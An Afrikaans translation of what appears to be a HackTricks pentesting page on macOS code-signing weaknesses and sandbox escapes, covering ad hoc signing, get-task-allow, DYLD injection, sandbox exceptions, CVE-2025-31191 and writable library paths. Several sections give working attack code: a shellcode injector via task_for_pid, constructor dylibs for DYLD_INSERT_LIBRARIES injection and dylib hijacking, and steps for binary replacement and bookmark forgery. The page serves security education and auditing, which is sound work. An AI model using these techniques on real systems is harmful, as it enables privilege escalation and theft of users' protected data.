# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>macOS-kodeondertekeningswakhede en sandbox-ontsnappings

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Ad hoc-ondertekende binaries

### <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

**Ad hoc-ondertekening** (`CS_ADHOC`) skep ’n kodehandtekening met **geen sertifikaatketting**. Dit bereken steeds ’n hash van die ondertekende kode, sodat wysiging tydens validering opgespoor kan word, maar dit verskaf geen ontwikkelaaridentiteit wat ’n ander komponent kan verifieer nie. As jy die uitvoerbare lêer vervang en weer onderteken, lewer dit ’n ander CodeDirectory/CDHash op.<sup>[[1]](#references)[[4]](#references)</sup>

Op Apple Silicon-Macs moet alle uitvoerbare lêers minstens ’n ad hoc-handtekening hê. Dit beteken dat jy ad hoc-handtekeninge op baie ontwikkelingsnutsgoed, Homebrew-pakkette en derdepartyhulpmiddels sal aantref.

### <span class="translation-source-anchor" id="why-this-matters"></span>Waarom dit saak maak

- **Geen verifieerbare ondertekenaaridentiteit nie** — kontroles wat slegs ’n pad, ’n ad hoc-status of ’n ongepinde identifiseerder aanvaar, kan nie vasstel wie die binary vervaardig het nie.
- Ad hoc-ondertekende derdeparty-binaries in **bevoorregte posisies** (FDA, daemons, hulpprogramme) is hoëprioriteitteikens wanneer hul lêer of ’n ouergids skryfbaar is.
- ’n CDHash-, designated-requirement- of requirement-gesteunde TCC-kontrole **merk wel** vervanging op. ’n Padgebaseerde beleid doen dit moontlik nie; ondersoek die werklike vereiste en toets die toestemming weer eerder as om aan te neem dat dit ná herondertekening bly geld.

### <span class="translation-source-anchor" id="discovery"></span>Ontdekking

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Aanval: vervanging van binaries

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Ontfoutbare prosesse (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Basiese inligting

Die **`com.apple.security.get-task-allow`** -toestemming (of `CS_GET_TASK_ALLOW`-vlag) laat ’n gemagtigde ontfouter toe om die proses se taakpoort te verkry, selfs wanneer Hardened Runtime dit normaalweg sou verhoed. ’n Ontfouter wat daarin slaag, kan geheue lees, registers wysig, kode inspuit en uitvoering beheer.<sup>[[3]](#references)</sup>

Dit is **slegs vir ontwikkelingsweergawes** bedoel. Sommige derdeparty-binaries word egter met hierdie toestemming in produksie versprei.

> [!CAUTION]
> ’n Produksie-binary met `get-task-allow` is ’n kragtige uitbuitingsmiddel. `taskgated`, die oproeper se identiteit, sandbox-beperkings, ontfoutertoestemmings en magtiging vir Developer Tools beïnvloed steeds of ’n bepaalde kliënt die taakpoort kan verkry; toets met beide `lldb`/`debugserver` en die beoogde kode-inspuiter. Sodra aanhegting slaag, loop die ingespuite kode met die teiken se toestemmings, TCC-toestemmings en sekuriteitskonteks.

### <span class="translation-source-anchor" id="discovery-1"></span>Ontdekking

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Aanval: inspuiting via taakpoort

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Geen biblioteekvalidering + DYLD-omgewing

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Runtimebiblioteek-validering uitskakel

Die private aanspraak **`com.apple.private.security.clear-library-validation`** deaktiveer nie biblioteekvalidering wanneer die proses begin nie. Dit laat die proses eerder toe om tydens uitvoering `csops(..., CS_OPS_CLEAR_LV, ...)` op homself aan te roep. XNU vee dan `CS_REQUIRE_LV | CS_FORCED_LV` uit, mits die aanroeper die aanspraak het en aan die hanteerder se bykomende kontroles voldoen. Gevolglik kan ’n proses eers ’n geskikte teiken vir biblioteekinvoeging word nadat dit die kodepad bereik wat biblioteekvalidering uitskakel.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Die noodlottige kombinasie

Wanneer ’n binêre lêer **albei** het:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (laai enige dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (aanvaar DYLD-omgewingsveranderlikes)

Dit is ’n kode-invoegingskombinasie met groot waarde, omdat Hardened Runtime beide die onbetroubare biblioteek en die DYLD-omgewingsveranderlike toelaat. Die bekendstellingskonteks kan DYLD-veranderlikes steeds skoonmaak (byvoorbeeld in beskermde of bevoorregte uitvoeringspaaie), dus moet jy die presiese aanroeping verifieer eerder as om die aanspraakpaar as onvoorwaardelik te beskou.

### <span class="translation-source-anchor" id="discovery-2"></span>Ontdekking

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Aanval: DYLD_INSERT_LIBRARIES-invoeging

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Tydelike sandbox-uitsonderings

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Hoe dit die sandbox verswak

Tydelike sandbox-uitsonderings (`com.apple.security.temporary-exception.*`) skep gate in die App Sandbox:<sup>[[2]](#references)</sup>

| Uitsondering | Wat dit toelaat |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Koppel aan stelselwye XPC/Mach-dienste |
| `temporary-exception.files.absolute-path.read-write` | Lees/skryf lêers buite die app-houer |
| `temporary-exception.iokit-user-client-class` | Maak IOKit-gebruikersklientverbindings oop |
| `temporary-exception.shared-preference.read-only` | Lees ander programme se voorkeure |
| `temporary-exception.files.home-relative-path.read-write` | Kry toegang tot paaie relatief tot `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach-opsoekuitsonderings = primitief vir sandbox-ontsnapping

Die gevaarlikste uitsondering is **mach-lookup** — dit laat ’n toepassing in ’n sandbox toe om met bevoorregte daemone te kommunikeer:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Aanval: Ontsnapping uit die sandbox via Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Kode-ondertekeningskontroles is nie XPC-kliëntintegriteit nie

’n XPC-diens kan ’n verbinding staaf deur die kode-ondertekeningstoestand uit sy ouditteken te haal en ’n Apple-**platformbinêr** of ’n kliënt met `CS_REQUIRE_LV`/`CS_FORCED_LV` te aanvaar. Hierdie toetse beskryf die uitvoerbare lêer en geselekteerde prosesvlae; dit bewys nie dat die huidige adresruimte slegs vertroude kode bevat nie. Navorsing oor ImageCapture-dienste het getoon dat ’n Apple-binêr waarin kode ingespuit kan word, soos `/bin/ls`, ’n aanvaller se dylib via `DYLD_INSERT_LIBRARIES` kon laai en daarna as ’n platformkliënt kon koppel. ’n Opvolgkontrole vir biblioteekvalideringsvlae is ook omseil voordat Apple die diens verander het om in macOS 15 sy private magtigingsreg te vereis.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Aanvallende ouditwerkvloei

1. Ontleed `listener:shouldAcceptNewConnection:` (of die ekwivalente laevlak-XPC-hanteerder) om besluite te identifiseer wat slegs op `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` of `CS_FORCED_LV` berus.
2. Lys Apple-ondertekende kliënte wat met die protokol kan kommunikeer en ondersoek dan Hardened Runtime en magtigingsregte. ’n Platformhandtekening alleen is nie ’n bewys dat DYLD-inspuiting geblokkeer word nie.
3. Toets die kandidaat op die **teiken-macOS-bou**. As ’n konstruktor-dylib laai, maak die diensverbinding vanuit daardie konstruktor sodat die ouditteken aan die aanvaarde platformproses behoort.
4. Toets elke verskafferpleister weer: die byvoeging van nog ’n veranderbare prosesstatusvlag by dieselfde magtigingsbesluit verwyder moontlik nie die confused-deputy-primitief nie.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> DYLD-gedrag, AMFI-beleid en dienstekontroles verander tussen macOS-vrystellings. Mislukking op ’n volledig gelapte gasheer bewys nie dat dieselfde ketting op die kwesbare vrystelling misluk het nie.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Vervalsing van sekuriteitsbeperkte boekmerke (CVE-2025-31191)

Sekuriteitsbeperkte boekmerke bewaar ’n gebruiker se lêerkeuse tussen toepassingslanserings. ’n Sandbox-uitbreiding is aan die selflaaisessie gebonde, daarom valideer `ScopedBookmarkAgent` dit en skep ’n langlewende HMAC-gewaarborgde boekmerk; wanneer die toepassing daardie boekmerk later aanbied, valideer die agent dit en reik ’n nuwe sandbox-uitbreiding uit. Die ondertekeningsgeheim word in die aanmeldsleutelhouer gestoor, en ’n toepassingspesifieke sleutel word met die bondelidentifiseerder afgelei.<sup>[[7]](#references)</sup>

Op geaffekteerde stelsels het die sleutelhouer-ACL ’n onvertroude proses verhinder om die geheim van `com.apple.scopedbookmarksagent.xpc` te **lees** , maar nie om dit te skrap nie. ’n Gekompromitteerde toepassing in ’n sandbox kon die item met ’n bekende geheim en ’n aanvallerbeheerde ACL vervang, die toepassingspesifieke HMAC-sleutel aflei, inskrywings in die skryfbare boekmerk-plist van die houer vervals en `ScopedBookmarkAgent` vra om dit vir lêertoegang-uitbreidings om te ruil. Dit het enige toepassing in ’n sandbox wat sekuriteitsbeperkte boekmerke gebruik, in ’n moontlike ontsnappingsroete uit die sandbox met arbitrêre lêertoegang verander, sonder dat ’n bykomende lêerkieserinteraksie nodig was. Apple het die probleem reggestel in die sekuriteitsopdaterings van 31 Maart 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Triage en aanvalsketting

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Die ontginningsvolgorde op ’n kwesbare gasheer is:

1. Verkry kode-uitvoering binne ’n toepassing in ’n sandbox wat aanhoudende sekuriteitsbeperkte boekmerke gebruik.
2. Vervang die agent se sleutelhanger-ondertekeningsitem met ’n bekende geheim en ’n permissiewe ACL.
3. Bereken `HMAC-SHA256(key=known_secret, data=bundle_id)` en vervals ’n boekmerk vir ’n nuttige pad in die toepassing se skryfbare boekmerkbewaarplek.
4. Laat die toepassing se gewone boekmerk-oplossingspad loop sodat `ScopedBookmarkAgent` ’n sandkaskuitbreiding terugstuur.
5. Gebruik die nuwe lêertoegang om ’n uitvoerings- of datateiken buite die sandbox, wat vir daardie gebruiker beskikbaar is, te oorskryf.

Dit is ’n **tegniek vir ’n gelapte weergawe**: gebruik dit om die vertrouensgrens te verstaan en ongepatchte stelsels te beoordeel, nie as ’n aanname oor huidige weergawes nie. Fokus vir huidige toetsing op boekmerkontleding, identiteitsbinding, die lewensiklus van sleutelhangeritems en verwarde-instaanbedienergedrag rondom die agent.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Privaat Apple-geregtigdhede

### <span class="translation-source-anchor" id="what-they-are"></span>Wat dit is

Entitlements met die voorvoegsel `com.apple.private.*` begin, dui op private vermoëns. **Moenie aflei dat ondernemingsondertekening, MDM of verspreiding buite die App Store dit magtig nie.** Op macOS vereis beperkte entitlements magtiging in ’n voorsieningsprofiel; sommige openbare App Sandbox- en Hardened Runtime-entitlements is onbeperk. ’n Sleutel wat deur `codesign` vertoon word, is ’n bewering, nie bewys dat die voorsieningsprofiel dit magtig of dat ’n beskermde bewerking sal slaag nie.<sup>[[8]](#references)</sup>

Sien die [katalogus van gevaarlike entitlements](macos-dangerous-entitlements.md) vir vereistes spesifiek vir elke vermoë en die onderskeid tussen debugger- en teikenkant-entitlements.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Gevaarlike private geregtigdhede

| Geregtigdheid | Vermoë |
|---|---|
| `com.apple.private.tcc.manager` | Volledige lees-/skryftoegang tot die TCC-databasis |
| `com.apple.private.tcc.allow` | Toegang tot spesifieke TCC-dienste |
| `com.apple.private.security.no-sandbox` | Loop sonder ’n sandbox |
| `com.apple.private.iokit` | Direkte toegang tot IOKit-drywers |
| `com.apple.private.kernel.\*` | Toegang tot die kernelkoppelvlak |
| `com.apple.private.xpc.launchd.job-label` | Registreer/bestuur launchd-take |
| `com.apple.rootless.install` | Skryf na SIP-beskermde paaie |

### <span class="translation-source-anchor" id="discovery-3"></span>Ontdekking

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Pasgemaakte sandbox-profiele (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Wat dit is

Binêre lêers kan saam met **pasgemaakte sandbox-profiele** verskeep word wat in SBPL (Seatbelt Profile Language) geskryf is. Hierdie profiele kan meer beperkend OF **meer permissief** as die verstek App Sandbox wees.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Oudit van pasgemaakte profiele

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Skryfbare biblioteekpaaie

### <span class="translation-source-anchor" id="what-they-are-2"></span>Wat dit is

Wanneer ’n binêre lêer ’n dinamiese biblioteek laai vanaf ’n pad waarop die huidige gebruiker **skryfregte het**, kan die biblioteek met kwaadwillige kode vervang word.

### <span class="translation-source-anchor" id="discovery-4"></span>Ontdekking

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Aanval: vervanging van dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Apple Developer — Gids vir kode-ondertekening](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — App-sandkas](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple-ontwikkelaar — Regte](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (`CS_OPS_*`-bewerkings en `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (`csops` / `CS_OPS_CLEAR_LV`-hanteerder)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [’n Nuwe era van macOS-sandkas-ontsnappings: ’n Ondersoek na ’n misgekykte aanvalsvlak en die ontdekking van meer as 10 nuwe kwesbaarhede](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Ontleding van CVE-2025-31191: ’n macOS-sandkaskom-ontsnapping gebaseer op sekuriteitsbeperkte boekmerke](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Binne kodeondertekening: voorsieningsprofiele](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
